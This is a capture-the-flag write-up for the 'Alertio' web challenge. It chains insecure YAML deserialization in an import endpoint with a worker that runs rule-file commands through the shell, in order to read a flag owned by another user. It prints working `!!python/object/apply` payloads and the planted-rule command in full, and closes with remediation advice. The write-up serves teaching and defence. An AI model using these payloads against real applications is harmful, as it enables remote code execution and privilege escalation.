# Alertio — Hack the Web 2026 CTF

| | |
|---|---|
| **Event** | Hack the Web 2026 CTF (Peshawar Pentesters) |
| **Category** | Web |
| **Difficulty** | Medium |
| **Points** | 500 |
| **Author (solve)** | L0v3l4c3 |
| **Flag** | `WEBVERSE{32af440e543…}` (redacted) |

---

## TL;DR

Alertio is a monitoring/alerting console. Alerting policies are imported as
YAML. The import endpoint parses them with **`yaml.unsafe_load()`**, giving
**remote code execution as the `web` user** on the first request.

The flag, however, is owned by a *different* user (`worker`) and is mode `0600`,
so `web` can't read it directly. A **separate evaluation worker**, running as
`worker`, reads rule files from a directory that `web` can write to and executes
each firing rule's `command` field through `subprocess.run(..., shell=True)`.

Chaining the two: use the YAML RCE (as `web`) to drop a malicious rule file into
the worker's rules directory with `command: cat /flag.txt`. The worker picks it
up, runs it **as `worker`**, and writes the output into a results file the `web`
user can read — leaking the flag.

> **Vulnerabilities:** insecure deserialization (CWE-502) → command injection /
> privilege pivot via a trusted directory (CWE-78).

---

## Recon

The app exposes four areas: **Overview**, **Monitors**, **Import policy**, and
**Docs**. Three seeded monitors exist, keyed off live metrics:

| Monitor | Condition | Action |
|---|---|---|
| Elevated error rate | `errors > 1/min` | `log` |
| High CPU | `cpu > 85%` | `slack` |
| p99 latency | `latency > 250ms` | `email` |

The **Docs** page gave away the architecture:

- *"Alertio separates **defining** rules from **evaluating** them."*
- *"A separate **evaluation worker** checks every rule on a short loop."*
- *"Actions execute on the evaluation worker, **not in the web console**."*
- *"Rules round-trip as **YAML**."*

The **Import policy** page accepts a YAML document and renders its `message`
field as "notification text". The documented schema:

```yaml
name: On-call escalation
message: p99 latency breached on check-xyz
action: email          # log | slack | email | webhook
severity: high
```

The `message` field is described as *"rendered notification text"* — the obvious
template-injection candidate.

### SSTI? No.

Importing probes for every common engine returned them **verbatim** in the
preview:

```
{{7*7}} | ${7*7} | <%= 7*7 %> | #{7*7}   ->   {{7*7}} | ${7*7} | <%= 7*7 %> | #{7*7}
```

The console preview is a plain echo. The monitor polling endpoint (`/alerts`)
confirmed the worker output was a canned string too:

```json
{ "id": "seed-err", "action": "log", "state": "firing",
  "output": "[log] alert notification dispatched" }
```

So the `message` field is **not** a template sink. The interesting word in the
docs was **YAML**.

---

## Vulnerability 1 — Insecure YAML deserialization (RCE as `web`)

The import handler in `app.py`:

```python
# app.py (import route)
data = yaml.unsafe_load(raw)          # <-- attacker-controlled YAML
...
pid = save_policy({"name": name, "monitor": monitor_id,
                   "message": _to_text(message), ...})
```

`yaml.unsafe_load()` resolves arbitrary Python tags, so a policy can construct
objects at parse time. Proof:

```yaml
name: pwn
message: !!python/object/apply:subprocess.check_output
  - ["sh","-c","id; ls -la /"]
action: log
severity: high
```

The rendered `message` on the policy page returned the command output:

```
uid=1101(web) gid=1101(web) groups=1101(web),999(alertio)
...
-rw------- 1 worker worker 43 Dec  5 16:53 flag.txt
```

**RCE achieved** — but as `web`, and `/flag.txt` is `0600 worker:worker`.
Reading it directly returns nothing.

---

## Mapping the environment

Using the `web` RCE to read the container (`/entrypoint.sh`, supervisor config,
and the source under `/opt/alertio`):

**`entrypoint.sh`** — provisions two unprivileged users and three shared dirs:

```bash
printf '%s\n' "$FLAG_VALUE" > /flag.txt
chown worker:worker /flag.txt
chmod 600 /flag.txt                       # only `worker` can read the flag

mkdir -p /opt/alertio/results
chown worker:alertio /opt/alertio/results
chmod 2775 /opt/alertio/results           # setgid, group `alertio` writable

mkdir -p /opt/alertio/policies
chown web:alertio /opt/alertio/policies
chmod 2775 /opt/alertio/policies
exec /usr/bin/supervisord -c /etc/supervisor/conf.d/alertio.conf
```

**`supervisord` config** — two separate processes, two separate users:

```ini
[program:web]      ; gunicorn console
user=web
[program:worker]   ; evaluation loop
user=worker
command=/usr/bin/python3 /opt/alertio/worker.py
```

**Directory ownership under `/opt/alertio`:**

```
drwxrwsr-x web    alertio  rules.d     <- web can WRITE here
drwxrwsr-x web    alertio  policies
drwxrwsr-x worker alertio  results     <- worker writes, group alertio reads
```

Two facts unlock the pivot:

1. `web` is in the **`alertio`** group (`groups=...,999(alertio)`), so it can
   **read** whatever `worker` writes into `results/`.
2. `rules.d/` is **owned by `web`** (`drwxrwsr-x web alertio`), so `web` can
   **write new rule files** that the `worker` will trust.

---

## Vulnerability 2 — Worker executes rule `command` with `shell=True`

**`worker.py`** reads every JSON rule file and, for firing rules, runs the
rule's `command` through the shell **as `worker`**, recording the output:

```python
RULES_DIR = "/opt/alertio/rules.d"
RESULTS   = "/opt/alertio/results/results.json"

for f in sorted(glob.glob(os.path.join(RULES_DIR, "*.json"))):
    rule = json.load(open(f))
    value = READINGS.get(rule.get("metric", ""), 0)
    if rule.get("enabled", True) and fires(value, rule.get("op"), rule.get("threshold")):
        command = rule.get("command", "")
        r = subprocess.run(command, shell=True, capture_output=True, text=True, timeout=5)
        output = (r.stdout + r.stderr).strip()[:4000]
        alerts[name] = {"state": "firing", "value": value, "output": output}
# ... json.dump(alerts) -> RESULTS
```

The web app normally sets `command` to a fixed notifier script path, but
`worker.py` trusts **any** `command` in **any** JSON file in `rules.d/` — a
directory the `web` user can write to.

---

## Exploitation — chaining both bugs

### Step 1 — Plant a malicious rule (via `web` RCE)

Import this policy (unattached). The `yaml.unsafe_load` executes as `web` and
writes a rule file into the worker's trusted directory. `cpu` reads `42`, so
`cpu > 0` fires on the next cycle:

```yaml
name: pwn
message: !!python/object/apply:subprocess.check_output
  - ["sh","-c","printf '%s' '{\"name\":\"PWNFLAG\",\"metric\":\"cpu\",\"op\":\">\",\"threshold\":0,\"enabled\":true,\"command\":\"cat /flag.txt\"}' > /opt/alertio/rules.d/zz_pwn.json; cat /opt/alertio/rules.d/zz_pwn.json"]
action: log
severity: high
```

### Step 2 — Read the result (via `web` RCE)

Within ~5s the worker runs `cat /flag.txt` **as `worker`** and writes the output
to `results.json`, readable by `web` through the `alertio` group:

```yaml
name: pwn
message: !!python/object/apply:subprocess.check_output
  - ["sh","-c","cat /opt/alertio/results/results.json"]
action: log
severity: high
```

Rendered output:

```json
{ "updated": 1796491702, "alerts": {
  "Elevated error rate": {"state": "firing", "value": 3, "output": "[log] alert notification dispatched"},
  "High CPU":    {"state": "ok", "value": 42, "output": ""},
  "p99 latency": {"state": "ok", "value": 120, "output": ""},
  "PWNFLAG":     {"state": "firing", "value": 42, "output": "WEBVERSE{32af440e543…}"}
}}
```

> The `PWNFLAG` monitor also shows up on the Overview page with the flag in its
> "last action output".

### Flag

```
WEBVERSE{32af440e543…}   # redacted — solve it yourself ;)
```

---

## Why the privilege split matters

This is a two-stage challenge by design. A single `yaml.unsafe_load` RCE is not
enough, because the console runs as `web` and the flag belongs to `worker`. The
intended path forces you to notice the **trust boundary between the two
processes** and abuse the one directory that bridges them (`rules.d/`, writable
by `web`, consumed by `worker`).

---

## Remediation

1. **Never use `yaml.unsafe_load` / `yaml.load` on untrusted input.** Use
   `yaml.safe_load()`, which rejects `!!python/...` tags. This alone kills
   stage 1.
2. **Don't shell out to attacker-influenced data.** The worker should map an
   `action` enum to a fixed, hardcoded notifier and call it with
   `subprocess.run([...], shell=False)` — never execute a free-form `command`
   field from a rule file.
3. **Validate rule files against a strict schema** (allow only known keys;
   reject any `command`). Treat `rules.d/` as untrusted input, not config.
4. **Tighten the trust boundary between processes.** The `web` user should not
   be able to write files that the `worker` process will execute. Separate the
   groups, or have the worker read only files it owns.
5. Drop the shared `alertio` group read path for sensitive output, or scrub
   command output before persisting it.

---

## Takeaways

- "Rules round-trip as YAML" was the tell — the sink was the **parser**, not a
  template engine. Verbatim echoes ruled SSTI out fast.
- When RCE lands as the "wrong" user, enumerate **users, groups, and directory
  ownership** before reaching for a kernel exploit. Here a group membership and
  a single writable directory were the whole privesc.
